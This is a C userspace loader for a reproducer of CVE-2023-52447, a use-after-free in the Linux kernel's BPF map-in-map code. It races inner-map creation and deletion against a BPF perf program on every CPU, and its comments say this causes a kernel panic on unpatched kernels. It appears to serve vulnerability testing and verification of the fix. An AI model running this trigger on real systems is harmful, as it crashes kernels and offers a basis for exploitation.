// SPDX-License-Identifier: GPL-2.0
//
// CVE-2023-52447 reproducer - userspace loader
//
// Loads the BPF perf event program, attaches it on all CPUs at 997 Hz,
// then races map-in-map insertion/deletion against BPF access to trigger
// a use-after-free in the kernel's BPF map-in-map handling.
//
// On vulnerable kernels (pre-fix), this should cause a page fault panic
// in array_map_lookup_elem. The fix (commit 876673364161) defers inner
// map freeing through multiple RCU grace periods.

#define _GNU_SOURCE
#include <errno.h>
#include <linux/perf_event.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/resource.h>
#include <sys/syscall.h>
#include <unistd.h>

#include <bpf/bpf.h>
#include <bpf/libbpf.h>

#include "repro.skel.h"

#define SAMPLE_FREQ 997
#define INNER_MAP_MAX_ENTRIES 7000000

static volatile sig_atomic_t running = 1;

static void sig_handler(int sig) {
  (void)sig;
  running = 0;
}

static int open_perf_event(int cpu) {
  struct perf_event_attr attr = {
      .size = sizeof(attr),
      .type = PERF_TYPE_SOFTWARE,
      .config = PERF_COUNT_SW_CPU_CLOCK,
      .sample_freq = SAMPLE_FREQ,
      .freq = 1,
  };

  return syscall(SYS_perf_event_open, &attr, -1, cpu, -1, PERF_FLAG_FD_CLOEXEC);
}

int main(void) {
  struct repro_bpf *skel = NULL;
  struct bpf_link **links = NULL;
  int *perf_fds = NULL;
  int *inner_fds = NULL;
  int nr_cpus, outer_fd;
  int err = 0;

  // BPF_F_MMAPABLE _seems_ to make the repro a bit faster but it's not
  // necessary to trigger the bug.
  LIBBPF_OPTS(bpf_map_create_opts, opts, /* .map_flags = BPF_F_MMAPABLE */);

  signal(SIGINT, sig_handler);
  signal(SIGTERM, sig_handler);

  nr_cpus = sysconf(_SC_NPROCESSORS_ONLN);
  setbuf(stdout, NULL);

  printf("CVE-2023-52447 reproducer\n");
  printf("CPUs: %d, sample freq: %d Hz, inner map entries: %d\n", nr_cpus,
         SAMPLE_FREQ, INNER_MAP_MAX_ENTRIES);
  system("uname -a");
  //	sleep(1);

  /* Bump memlock rlimit for kernels < 5.11 */
  struct rlimit rlim = {RLIM_INFINITY, RLIM_INFINITY};
  setrlimit(RLIMIT_MEMLOCK, &rlim);

  skel = repro_bpf__open();
  if (!skel) {
    fprintf(stderr, "Failed to open BPF skeleton\n");
    return 1;
  }

  int shape_fd = bpf_map_create(BPF_MAP_TYPE_ARRAY, "inner", sizeof(__u32),
                                sizeof(__u64), INNER_MAP_MAX_ENTRIES, &opts);
  if (shape_fd < 0) {
    fprintf(stderr, "shape bpf_map_create: %s\n", strerror(errno));
    err = -errno;
    goto cleanup;
  }

  err = bpf_map__set_inner_map_fd(skel->maps.outer_map, shape_fd);
  if (err < 0) {
    fprintf(stderr, "bpf_map__set_inner_map_fd: %s\n", strerror(errno));
    err = -errno;
    goto cleanup;
  }

  err = repro_bpf__load(skel);
  if (err) {
    fprintf(stderr, "Failed to load BPF: %s\n", strerror(-err));
    goto cleanup;
  }

  struct bpf_map *programs = skel->maps.programs;
  int zero = 0;
  int prog_fd = bpf_program__fd(skel->progs.on_event);
  if (prog_fd < 0) {
    fprintf(stderr, "bpf_program__fd: %s\n", strerror(errno));
    goto cleanup;
  }

  err = bpf_map_update_elem(bpf_map__fd(programs), &zero, &prog_fd, BPF_ANY);
  if (err) {
    fprintf(stderr, "progs map_update_elem: %s\n", strerror(errno));
    goto cleanup;
  }

  perf_fds = calloc(nr_cpus, sizeof(int));
  links = calloc(nr_cpus, sizeof(struct bpf_link *));
  inner_fds = calloc(nr_cpus, sizeof(int));
  if (!perf_fds || !links || !inner_fds) {
    fprintf(stderr, "Out of memory\n");
    err = -ENOMEM;
    goto cleanup;
  }

  printf("Set up perf counters\n");
  for (int i = 0; i < nr_cpus; i++) {
    perf_fds[i] = open_perf_event(i);
    if (perf_fds[i] < 0) {
      fprintf(stderr, "perf_event_open CPU %d: %s\n", i, strerror(errno));
      err = -errno;
      goto cleanup;
    }

    links[i] =
        bpf_program__attach_perf_event(skel->progs.on_event, perf_fds[i]);
    if (!links[i]) {
      fprintf(stderr, "Attach CPU %d: %s\n", i, strerror(errno));
      err = -errno;
      goto cleanup;
    }
  }

  outer_fd = bpf_map__fd(skel->maps.outer_map);

  printf("Attached. Racing map insert/delete...\n");
  printf("On vulnerable kernels this will cause a kernel panic.\n");
  printf("Press Ctrl+C to stop.\n\n");

  unsigned long iterations = 0;

  while (running) {
    /*
     * Phase 1: Create inner maps and insert into outer map.
     * Each CPU slot gets its own inner array map.
     */
    // printf("Create inner maps\n");
    for (int i = 0; i < nr_cpus; i++) {
      int map = bpf_map_create(BPF_MAP_TYPE_ARRAY, "inner", sizeof(__u32),
                               sizeof(__u64), INNER_MAP_MAX_ENTRIES, &opts);
      if (map < 0) {
        fprintf(stderr, "bpf_map_create: %s\n", strerror(errno));
        err = -errno;
        goto cleanup;
      }
      inner_fds[i] = map;
      // __u32 key = i;
      err = bpf_map_update_elem(outer_fd, &i, &inner_fds[i], BPF_ANY);
      if (err) {
        fprintf(stderr, "map_update_elem: %s outer_fd: %d i: %i\n",
                strerror(errno), outer_fd, i);
        goto cleanup;
      }
    }

    /*
     * Phase 2: Close userspace fds. Now the outer map holds
     * the only reference to each inner map. When we delete
     * from the outer map, the refcount drops to 0 and the
     * inner map is immediately scheduled for freeing.
     */
    // printf("Close userspace fds\n");
    for (int i = 0; i < nr_cpus; i++)
      close(inner_fds[i]);

    /*
     * Phase 3: Delete inner maps from the outer map.
     *
     * This calls bpf_map_fd_put_ptr() -> bpf_map_put() on
     * each inner map. With refcount at 0, the kernel schedules
     * map freeing.
     *
     * The bug (CVE-2023-52447): the free path doesn't wait
     * for all RCU grace periods before freeing the inner map's
     * memory. If a BPF program on another CPU is currently
     * iterating over the inner map (holding a raw pointer from
     * a prior bpf_map_lookup_elem on the outer map), it will
     * access freed memory -> page fault -> kernel panic.
     */
    // printf("Delete inner maps\n");
    for (int i = 0; i < nr_cpus; i++) {
      __u32 key = i;
      bpf_map_delete_elem(outer_fd, &key);
    }

    iterations++;
    if (iterations % 10 == 0)
      printf("%lu iterations...\n", iterations);
  }

  printf("\nStopped after %lu iterations. Kernel survived.\n", iterations);

cleanup:
  if (links) {
    for (int i = 0; i < nr_cpus; i++) {
      if (links[i])
        bpf_link__destroy(links[i]);
    }
  }
  if (perf_fds) {
    for (int i = 0; i < nr_cpus; i++) {
      if (perf_fds[i] > 0)
        close(perf_fds[i]);
    }
  }
  free(links);
  free(perf_fds);
  free(inner_fds);
  repro_bpf__destroy(skel);

  return err ? 1 : 0;
}
